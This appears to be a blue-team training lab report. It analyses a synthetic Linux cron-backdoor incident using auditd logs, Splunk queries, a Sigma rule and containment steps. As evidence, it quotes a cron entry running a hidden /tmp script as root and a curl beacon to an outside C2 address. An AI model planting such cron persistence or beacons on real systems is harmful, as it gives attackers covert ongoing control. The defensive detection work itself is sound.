<div align="center">

# 🔐 LAB 06 — THE CRON BACKDOOR: LINUX PERSISTENCE VIA AUDITD

### root SSH → vim script → tee cron file → cron spawn → curl C2

[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-Mapped-FF6600?style=for-the-badge&logo=mitre&logoColor=white)](https://attack.mitre.org/)
[![auditd](https://img.shields.io/badge/Logging-auditd-1F6FEB?style=for-the-badge&logoColor=white)]()
[![T1053.003](https://img.shields.io/badge/T1053.003-Cron-E01E2A?style=for-the-badge&logoColor=white)](https://attack.mitre.org/techniques/T1053/003/)
[![Status](https://img.shields.io/badge/Status-Contained%20%26%20Eradicated-2EA043?style=for-the-badge&logoColor=white)]()

**Analyst:** Gourav Kumar · **Programme:** GraySentinel DSOU — Blue Team Training · **Case:** SOC-006
**Date:** 26 December 2026 · **Environment:** linux-srv01 · auditd · aureport

> ⚠️ **Synthetic Lab Data** — No production or client data. No real systems targeted.

</div>

---

## 🎯 Mission Brief

<table>
<tr>
<td width="50%">

**🔴 Verdict**
`TRUE POSITIVE — MALICIOUS`

**📊 Severity**
`HIGH`

**⏱️ Dwell Time**
`5 minutes to first beacon`

</td>
<td width="50%">

**🖥️ Affected Asset**
`linux-srv01`

**👤 Account**
`root` (interactive TTY session)

**🗂️ Persistence**
`/etc/cron.d/syscheck` → `/tmp/.cache_sync.sh`

</td>
</tr>
</table>

---

## 📋 Executive Summary

> At **03:10:22 UTC**, an attacker opened a root shell on **linux-srv01** via SSH (TTY `pts0`). Using ordinary commands — `bash`, `cat`, `vim`, `tee` — they created a hidden script **`/tmp/.cache_sync.sh`** and planted a cron file **`/etc/cron.d/syscheck`** with the schedule `*/5 * * * * root /tmp/.cache_sync.sh`. **Five minutes later, cron fired**: `bash` executed the script, which ran `curl -s --max-time 2 http://10.10.10.10/ping` — a C2 beacon to an external host. The cron would re-fire every 5 minutes, giving the attacker persistent, unattended code execution as root.
>
> **The analytical key:** TTY `pts0` on the file write proves a **human typed the cron file** — not a package manager, not Ansible, not a sysadmin's scheduled job. The 03:15:00 exec has **no TTY** because cron runs non-interactively. **The TTY report (aureport --tty) is what separates the attacker's manual session from the automation they planted.** That distinction is what turns a routine "cron file changed" alert into a persistence-in-progress incident.
>
> **Containment:** delete `/etc/cron.d/syscheck` → delete `/tmp/.cache_sync.sh` and `/tmp/c2_beacon.log` → block `10.10.10.10` at egress → isolate linux-srv01 → review root shell history and `auth.log` for the SSH session.

---

## 🧬 Attack Chain — Kill Chain Visualization

```
┌─────────────┐   ┌─────────────┐   ┌─────────────┐   ┌─────────────┐   ┌─────────────┐
│  INITIAL    │──▶│  INTERACTIVE│──▶│  PERSISTENCE│──▶│  SCHEDULED  │──▶│  C2         │
│  ACCESS     │   │  SESSION    │   │  PLANTED    │   │  EXECUTION  │   │  BEACON     │
│  03:10:22   │   │  03:10:30   │   │  03:10:35   │   │  03:15:00   │   │  03:15:01   │
│  T1078      │   │  T1059.004  │   │  T1053.003  │   │  T1053.003  │   │  T1071.001  │
│             │   │             │   │             │   │             │   │             │
└─────────────┘   └─────────────┘   └─────────────┘   └─────────────┘   └─────────────┘
      │                 │                 │                 │                 │
      ▼                 ▼                 ▼                 ▼                 ▼
   root SSH         vim script         tee cron          cron → bash       curl POST
   (TTY pts0)       /tmp/.cache_sync   /etc/cron.d       /tmp/.cache       to 10.10.10.10
                                       /syscheck         _sync.sh          /ping (5-min)
```

---

## 🕒 Incident Timeline

| ⏰ Time (UTC) | 🔢 Source | 📝 Description | 🎯 ATT&CK |
| :--- | :---: | :--- | :--- |
| `03:10:22` | `aureport --tty` | `bash` — interactive shell opened (root SSH, `pts0`) | `T1078` Valid Accounts |
| `03:10:25` | `aureport --tty` | `cat` — file recon | — |
| `03:10:30` | `aureport --tty` | `vim /tmp/.cache_sync.sh` — script created | `T1059.004` Unix Shell |
| `03:10:35` | `auditd cron_modify` | `tee /etc/cron.d/syscheck` — CREATE, `tty=pts0` | `T1053.003` Cron |
| `03:15:00` | `auditd exec_tmp` | `cron → bash /tmp/.cache_sync.sh` — first firing | `T1053.003` Cron |
| `03:15:01` | `auditd exec_tmp` | `curl -s --max-time 2 http://10.10.10.10/ping` | `T1071.001` App Layer: Web |

**Attack narrative:** Root SSH access → interactive session typed by a human → script created → cron persistence planted → cron fires every 5 minutes → C2 beacon. The chain is **causal**: the cron file is the persistence mechanism, the script is the payload, and the beacon proves both are working.

---

## 🔍 Detection & Investigation

### 🔎 Query 1 — ausearch: cron_modify (File Watch)

```bash
sudo ausearch -k cron_modify -i --start today
```

| _time | host | user | process | file | nametype | tty | key |
| :--- | :--- | :--- | :--- | :--- | :---: | :---: | :--- |
| 2026-12-13 03:10:35 | linux-srv01 | root | tee | /etc/cron.d/syscheck | CREATE | **pts0** | cron_modify |

> **💡 Finding:** The cron file was written by **`tee`**, an interactive utility, from **`tty=pts0`** — a pseudo-terminal where a human typed. **`tee` is not how package managers or configuration-management tools install cron files** (those use `dpkg`, `rpm`, `systemd-tmpfiles`, Ansible's `template` module, etc.). The combination of `tee` + TTY + `03:10` at night is the highest-confidence indicator in this incident.

---

### 🔎 Query 2 — ausearch: exec_tmp (execve from /tmp)

```bash
sudo ausearch -k exec_tmp -i --start today
```

| _time | host | user | process | proctitle | parent | key |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| 2026-12-13 03:15:00 | linux-srv01 | root | bash | `/bin/bash /tmp/.cache_sync.sh` | cron | exec_tmp |
| 2026-12-13 03:15:01 | linux-srv01 | root | curl | `curl -s --max-time 2 http://10.10.10.10/ping` | bash | exec_tmp |

> **💡 Finding:** The parent is `cron` — proof the scheduled job executed. Five minutes exactly after the cron file was written (`*/5` schedule). The script then ran `curl` to an external IP — the beacon. Two events, five minutes, one clear causal chain.

---

### 🔎 Query 3 — aureport: TTY Interactive Session

```bash
sudo aureport --tty --start today -i
```

| time | auid | term | host | exe |
| :--- | :---: | :---: | :--- | :--- |
| 03:10:22 | 0 | pts0 | linux-srv01 | `/usr/bin/bash` |
| 03:10:25 | 0 | pts0 | linux-srv01 | `/usr/bin/cat` |
| 03:10:30 | 0 | pts0 | linux-srv01 | `/usr/bin/vim` |
| 03:10:35 | 0 | pts0 | linux-srv01 | `/usr/bin/tee` |

> **💡 Finding:** All four events have **`term=pts0`** — a pseudo-terminal. This is the **attacker's manual session**. Cron-spawned commands (like the `bash` at 03:15:00) have `term=(none)` because cron runs non-interactively. **The TTY report isolates the human**, and the exec_tmp report shows the automation. That separation is the forensic insight.

---

### 🔎 Query 4 — Splunk Equivalent (SIEM Correlation)

```spl
index=linux sourcetype=auditd key=cron_modify OR key=exec_tmp
| table _time, host, user, process, file, nametype, proctitle, parent, tty, key
| sort _time
```

**Expected result:** The cron file creation at 03:10:35 with `tty=pts0`, followed by the exec_tmp events at 03:15:00 with `tty=(none)` — same host, same user, same incident.

**Correlation query — prove the chain:**

```spl
(index=linux sourcetype=auditd key=cron_modify nametype=CREATE)
OR
(index=linux sourcetype=auditd key=exec_tmp)
| stats values(host) AS host values(user) AS user values(tty) AS ttys
    earliest(_time) AS first_event latest(_time) AS last_event count
| where count > 2
```

> **💡 Finding:** A single query across both audit keys proves the causal chain. **`cron_modify` CREATE → `exec_tmp` execve within 5 minutes on the same host** is the persistence signature.

---

### 🔎 Query 5 — The Malicious Script Content

```bash
cat /tmp/.cache_sync.sh
```

**Content (per lab):** the script runs `curl -s --max-time 2 http://10.10.10.10/ping`.

> **💡 Finding:** The script is a **beacon** — not a legitimate backup. Three tells: (1) `/tmp/` location (world-writable, cleared on reboot — nothing legitimate lives here), (2) dot-prefix `.cache_sync.sh` (hides from `ls`), (3) `curl` to an external IP with a short timeout (a "check-in" — if it gets no response within 2 seconds, the script exits rather than hang the cron job).

---

## 🔗 The Analytical Insight — TTY vs. No-TTY

This is the forensic distinction that makes this lab different from a routine "cron file changed" alert.

| Element | Interactive Session (Attacker) | Automated Cron |
| :--- | :--- | :--- |
| **`tty` field** | `pts0` | `(none)` |
| **Shows in `aureport --tty`?** | ✅ Yes | ❌ No |
| **Source** | Human at a terminal | Kernel cron daemon |
| **Commands** | `bash`, `cat`, `vim`, `tee` | `bash`, `curl` (spawned by cron) |
| **Time window** | 03:10:22 — 03:10:35 | 03:15:00 — 03:15:01 |
| **What it proves** | The attacker was on the box | The persistence mechanism works |

> **The insight:** a routine "cron file changed" alert is noise because it happens for many legitimate reasons. The alert only becomes a **persistence-in-progress incident** when you can prove a **human typed the file** (`tty=pts0`) AND a **cron-spawned process subsequently executed** the payload (`parent=cron`, no TTY). **`aureport --tty` gives you that separation — it's what turns a suspect event into a confirmed attack.**

---

## 🛡️ Containment & Eradication

<table>
<tr>
<th>✅ Containment Action</th>
<th>🔧 Method</th>
<th>📊 Result</th>
</tr>
<tr>
<td>Delete /etc/cron.d/syscheck</td>
<td><code>rm /etc/cron.d/syscheck</code></td>
<td>✅ Persistence mechanism removed</td>
</tr>
<tr>
<td>Delete /tmp/.cache_sync.sh + c2_beacon.log</td>
<td><code>rm /tmp/.cache_sync.sh /tmp/c2_beacon.log</code></td>
<td>✅ Payload removed (after forensic copy)</td>
</tr>
<tr>
<td>Block 10.10.10.10 at egress</td>
<td>Firewall + DNS sinkhole</td>
<td>✅ C2 channel severed</td>
</tr>
<tr>
<td>Isolate linux-srv01</td>
<td>Network quarantine</td>
<td>✅ Lateral movement prevented</td>
</tr>
<tr>
<td>Review root shell history + auth.log</td>
<td><code>/root/.bash_history</code>, <code>/var/log/auth.log</code></td>
<td>✅ Full attacker session reconstructed</td>
</tr>
</table>

### ✅ Eradication Verification

```spl
index=linux sourcetype=auditd key=cron_modify nametype=CREATE  # Result: 0 new events
index=linux sourcetype=auditd key=exec_tmp                     # Result: 0 new execve from /tmp
index=network sourcetype=firewall dest_ip=10.10.10.10          # Result: 0 connections
```

> 🟢 **Eradication confirmed** — no new cron file, no new execve from `/tmp`, no further connections to the C2 destination.

---

## 🧠 Detection Engineering — Sigma Rule

```yaml
title: Cron Persistence Chain — TTY File Write + Automated C2 Beacon
id: gs-dsou-lab06-2026
status: experimental
description: >
  Detects a Linux cron persistence chain: a cron file created from an
  interactive TTY (attacker typing) followed by the cron daemon spawning
  a script from /tmp (no TTY). Correlates the human input with the
  automated execution to distinguish an attacker-planted cron from a
  legitimate scheduled job.
author: Gourav Kumar
date: 2026-12-26
tags:
  - attack.initial_access    # T1078 Valid Accounts
  - attack.execution         # T1059.004 Unix Shell
  - attack.persistence       # T1053.003 Cron
  - attack.command_and_control # T1071.001 App Layer: Web
logsource:
  product: linux
  service: auditd
detection:
  cron_write_interactive:
    key: 'cron_modify'
    nametype: 'CREATE'
    tty: 'pts*'
  cron_spawn_tmp:
    key: 'exec_tmp'
    parent: 'cron'
  tmp_script:
    proctitle|contains: '/tmp/'
  c2_curl:
    proctitle|contains:
      - 'curl'
      - 'http://'
  timeframe: 10m
  condition: cron_write_interactive and cron_spawn_tmp and c2_curl
falsepositives:
  - Legitimate cron edits from an interactive session (verify change ticket and admin identity)
  - Authorised use of cron for /tmp scripts (should not exist — audit)
  - Legitimate curl by service accounts (verify destination and purpose)
level: critical
```

**📁 Full rule file:** [`detections/sigma-cron-backdoor.yml`](./detections/sigma-cron-backdoor.yml)

---

## 🧭 Containment Decision Analysis

Two actions were **incorrect**. Both share the same principle — never disable detection to reduce noise.

<table>
<tr>
<th>❌ Distractor Action</th>
<th>💡 Why It's Wrong</th>
</tr>
<tr>
<td><code>Uninstall cron from the server</code></td>
<td><strong>Cron is not the problem — the attacker's use of cron is the problem.</strong> Uninstalling cron breaks legitimate scheduled jobs across the host: backups, log rotation, monitoring agents, certificate renewals, package management auto-updates. Proportionality matters. You don't remove a legitimate service because an attacker abused it. <strong>Correct action:</strong> delete the specific malicious cron file, then audit all remaining cron jobs for similar patterns.</td>
</tr>
<tr>
<td><code>Disable auditd to reduce log noise</code></td>
<td><strong>Never disable security logging during an active incident.</strong> auditd is the forensic record — this entire lab's evidence comes from auditd: the cron_modify file watch, the exec_tmp execve, and the aureport --tty output. Disabling it destroys the investigation, prevents eradication verification, and may violate regulatory log retention (CERT-In 180-day mandate). <strong>Noise is a tuning problem</strong>: reduce noise by tuning auditd rules (e.g., adding exclusions for legitimate software), never by disabling the source.</td>
</tr>
</table>

**The principle:** Containment actions must be **proportional, targeted, and reversible** — and they must preserve **evidence and detection**. Uninstalling a service or disabling the audit subsystem is the incident-response equivalent of amputating a limb because the finger was cut.

---

## 🏆 Key Takeaways

<table>
<tr>
<td width="33%">

**👤 TTY vs. No-TTY Is the Signal**

`tty=pts0` means a human typed the command. `tty=(none)` means automation. **This distinction is what separates a routine cron update from an attacker-planted backdoor.** `aureport --tty` exists specifically to give you this separation — use it.

</td>
<td width="33%">

**📂 /tmp + dot-prefix = Malicious**

Nothing legitimate lives in `/tmp/` and is scheduled by cron. `/tmp` is world-writable and cleared on reboot. A **dot-prefixed filename** (`.cache_sync.sh`) hides from naive `ls` output. Combined with cron, this is a classic attacker pattern — no legitimate backup script is `/tmp/.cache_sync.sh`.

</td>
<td width="33%">

**⏱️ The Timing Is the Proof**

File created at 03:10:35, cron fired at 03:15:00 — exactly 5 minutes later, matching the `*/5` schedule. **The chain is causal**: if the cron file hadn't been planted, `bash` would not have spawned `/tmp/.cache_sync.sh`. Proof, not speculation.

</td>
</tr>
</table>

---

## 🧾 Audit Rules That Made This Detection Possible

For future Linux incidents, these are the auditd rules that caught this one:

```bash
# /etc/audit/rules.d/cron.rules

# 1. Watch all cron file locations for write/attribute-change events
-w /etc/crontab -p wa -k cron_modify
-w /etc/cron.d/ -p wa -k cron_modify
-w /var/spool/cron/ -p wa -k cron_modify
-w /var/spool/cron/crontabs/ -p wa -k cron_modify

# 2. Watch every execve with target directory = /tmp (the payload)
-a always,exit -F arch=b64 -S execve -F dir=/tmp -k exec_tmp
```

**Why each rule matters:**

| Rule | Catches | Would Miss Without |
| :--- | :--- | :--- |
| `-w /etc/cron.d/ -p wa -k cron_modify` | File write to `/etc/cron.d/syscheck` | **No detection at all** — cron file changes would be invisible |
| `-a ... -F dir=/tmp -k exec_tmp` | `bash /tmp/.cache_sync.sh` | **No proof of execution** — the cron file alone is not proof |
| `-p wa` (write + attribute) | `tee` (write) and `chmod` (attribute) | Attacker could `chmod` the cron file after writing |
| `-k` labels | Searchable keys via `ausearch -k` | Query would need full-text search — slow, noisy |

**The lesson:** auditd rules are a **detection asset** you have to maintain. If these rules aren't in place on every Linux host, the whole attack would have gone undetected — no alert, no evidence, no investigation. **Add them in your deployment baseline.**

---

<div align="center">

### 📊 Lab Metrics

| 🎯 Techniques Mapped | 🔍 Queries Written | 🛡️ Containment Actions | ❌ Distractors Rejected |
| :---: | :---: | :---: | :---: |
| **4** | **5** (auditd + SPL) | **5** | **2** |

---

*Completed in the GraySentinel DSOU lab environment. All artifacts are synthetic; no real systems were targeted.*
*Queries, audit rules, and Sigma rules are original work.*

**🔗 [Queries](./queries/queries.md) · [Sigma Rule](./detections/sigma-cron-backdoor.yml) · [Containment Analysis](./containment-analysis.md) · [Back to Portfolio](../../../README.md)**

</div>
